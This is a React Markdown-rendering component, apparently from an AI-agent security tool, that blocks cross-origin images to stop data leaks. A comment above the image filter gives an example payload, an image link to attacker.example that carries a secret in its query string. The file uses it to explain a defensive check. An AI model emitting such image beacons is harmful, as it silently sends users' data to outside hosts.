"use client";

import { type ComponentPropsWithoutRef, createContext, isValidElement, type ReactNode, useContext, useId } from "react";

import { ImageOff } from "lucide-react";
import ReactMarkdown, { type Components, type ExtraProps } from "react-markdown";
import remarkGfm from "remark-gfm";

import { BASE_PATH, withBasePath } from "@/lib/base-path";
import { httpHref } from "@/lib/http-href";
import { cn } from "@/lib/utils";

const PreContext = createContext(false);

function MarkdownPre({ node, children, ...p }: ComponentPropsWithoutRef<"pre"> & ExtraProps) {
  return (
    <PreContext.Provider value={true}>
      <pre className="my-1.5 overflow-auto rounded-md bg-muted/70 p-2.5 text-xs leading-relaxed" {...p}>
        {children}
      </pre>
    </PreContext.Provider>
  );
}

function MarkdownCode({ node, className, children, ...rest }: ComponentPropsWithoutRef<"code"> & ExtraProps) {
  const inPre = useContext(PreContext);
  const block = inPre || /language-/.test(className || "");
  return block ? (
    <code className={className ? `block font-mono text-xs ${className}` : "block font-mono text-xs"} {...rest}>
      {children}
    </code>
  ) : (
    <code className="break-all rounded bg-muted px-1 py-0.5 font-mono text-[0.85em]" {...rest}>
      {children}
    </code>
  );
}

// GFM uses a fixed label ID even when the reference and note IDs have a custom prefix.
const FootnoteLabelContext = createContext("footnote-label");

function MarkdownLink({ node, ...p }: ComponentPropsWithoutRef<"a"> & ExtraProps) {
  const label = useContext(FootnoteLabelContext);
  const className = "text-primary underline underline-offset-2";
  if (node?.properties.dataFootnoteRef) {
    return <a className={className} {...p} aria-describedby={label} />;
  }
  if (node?.properties.dataFootnoteBackref != null) {
    return <a className={className} {...p} />;
  }
  return <a className={className} target="_blank" rel="noreferrer" {...p} />;
}

function MarkdownH2({
  node,
  id,
  semantic,
  ...p
}: ComponentPropsWithoutRef<"h2"> & ExtraProps & { semantic?: boolean }) {
  const label = useContext(FootnoteLabelContext);
  const Heading = semantic ? "h2" : "div";
  return (
    <Heading
      className={semantic ? undefined : "mt-2 font-semibold text-sm"}
      id={id === "footnote-label" ? label : id}
      {...p}
    />
  );
}

// Images in agent and target text are fetched by the operator's browser as soon as
// they render, so ![x](https://attacker.example/?d=secret) would leak data without
// a click. Only same-origin images under /api/ and /uploads/ load.
// Both are the engine's own paths, so they load below /hunt: outside it, /api/ is AutoAR's API.
const IMAGE_PATH = new RegExp(`^(?:${BASE_PATH})?/(?:api|uploads)/`);

// sameOriginImageSrc returns the same-origin path to load for an image source, or
// undefined when the image must not load. The returned value is the normalized path
// (dot segments resolved), so what is checked is what the browser fetches.
export function sameOriginImageSrc(src: string | undefined, origin: string | undefined): string | undefined {
  if (!src || src.includes("\\")) {
    return undefined;
  }
  const base = origin ?? "http://origin.invalid";
  let url: URL;
  try {
    url = new URL(src, base);
  } catch {
    return undefined;
  }
  if (
    url.origin !== new URL(base).origin ||
    url.username !== "" ||
    url.password !== "" ||
    !IMAGE_PATH.test(url.pathname) ||
    /%(?:2f|5c)/i.test(url.pathname)
  ) {
    return undefined;
  }
  return withBasePath(url.pathname) + url.search + url.hash;
}

// GFM puts the disabled checkbox directly in a tight list item or in the
// first paragraph of a loose one. Only the task's inline text names it.
function labelTask(node: ExtraProps["node"], children: ReactNode) {
  if (!node || !Array.isArray(children)) return children;
  const box = children[0];
  if (
    !isValidElement<ComponentPropsWithoutRef<"input">>(box) ||
    box.type !== "input" ||
    box.props.type !== "checkbox"
  ) {
    return children;
  }
  // The Markdown renderer inserts a newline without a source position between
  // blocks, including escaped HTML. Keep soft breaks and the newline after <br>.
  const nextBlock = node.children.findIndex((child, i) => {
    if (child.type !== "text" || child.value !== "\n" || child.position) return false;
    const previous = node.children[i - 1];
    return previous?.type !== "element" || previous.tagName !== "br";
  });
  const end = nextBlock < 0 ? children.length : nextBlock;
  return (
    <>
      <label>
        <input {...box.props} />
        {children.slice(1, end)}
      </label>
      {children.slice(end)}
    </>
  );
}

// Tailwind-styled element overrides (no typography plugin in this project, so we
// style each element). `node` is stripped — it's not a valid DOM attribute.
const documentComponents: Components = {
  p: ({ node, children, ...p }) => (
    <p className="leading-relaxed" {...p}>
      {labelTask(node, children)}
    </p>
  ),
  li: ({ node, children, ...p }) => <li {...p}>{labelTask(node, children)}</li>,
  ul: ({ node, className, ...p }) => (
    <ul className={cn("my-1 list-disc space-y-0.5 ps-5 [&>.task-list-item]:list-none", className)} {...p} />
  ),
  ol: ({ node, className, ...p }) => <ol className={cn("my-1 list-decimal space-y-0.5 ps-5", className)} {...p} />,
  strong: ({ node, ...p }) => <strong className="font-semibold" {...p} />,
  a: MarkdownLink,
  h2: (p) => <MarkdownH2 {...p} semantic />,
  img: ({ node, src, alt, ...p }) => {
    const raw = typeof src === "string" ? src : undefined;
    const safe = sameOriginImageSrc(raw, typeof window === "undefined" ? undefined : window.location.origin);
    if (safe) {
      // biome-ignore lint/performance/noImgElement: same-origin API content, not a static asset next/image could optimize.
      return <img {...p} src={safe} alt={alt} className="my-1 max-w-full" />;
    }
    // Not loaded: show the alt text and the URL so the operator can choose to open it.
    const href = httpHref(raw);
    const label = (
      <>
        <ImageOff className="me-1 inline size-3.5 align-text-bottom" aria-hidden="true" />
        {alt}
        {alt && raw ? " " : null}
        {raw ? <span className="break-all font-mono text-xs">{raw}</span> : null}
      </>
    );
    return href ? (
      <a className="text-primary underline underline-offset-2" href={href} target="_blank" rel="noreferrer">
        {label}
      </a>
    ) : (
      <span className="text-muted-foreground">{label}</span>
    );
  },
  hr: () => <hr className="my-2 border-border" />,
  blockquote: ({ node, ...p }) => (
    <blockquote className="my-1 border-s-2 border-border ps-2.5 text-muted-foreground" {...p} />
  ),
  pre: MarkdownPre,
  code: MarkdownCode,
  table: ({ node, ...p }) => (
    <div className="my-1.5 overflow-x-auto">
      <table className="wrap-normal w-full border-collapse text-xs" {...p} />
    </div>
  ),
  th: ({ node, ...p }) => <th className="border border-border bg-muted/60 px-2 py-1 text-start font-medium" {...p} />,
  td: ({ node, ...p }) => <td className="border border-border px-2 py-1 align-top" {...p} />,
};

const components: Components = {
  ...documentComponents,
  h1: ({ node, ...p }) => <div className="mt-2.5 text-base font-semibold" {...p} />,
  h2: MarkdownH2,
  h3: ({ node, ...p }) => <div className="mt-1.5 text-sm font-medium text-foreground/90" {...p} />,
  h4: ({ node, ...p }) => <div className="mt-1.5 text-sm font-medium text-foreground/90" {...p} />,
};

export function Markdown({ text, semanticHeadings = false }: { text: string; semanticHeadings?: boolean }) {
  const prefix = `user-content-${useId()}-`;
  return (
    <div className="wrap-anywhere min-w-0 space-y-1.5 text-sm [&>*:first-child]:mt-0">
      <FootnoteLabelContext.Provider value={`${prefix}footnote-label`}>
        <ReactMarkdown
          remarkPlugins={[remarkGfm]}
          remarkRehypeOptions={{ clobberPrefix: prefix }}
          components={semanticHeadings ? documentComponents : components}
        >
          {text}
        </ReactMarkdown>
      </FootnoteLabelContext.Provider>
    </div>
  );
}
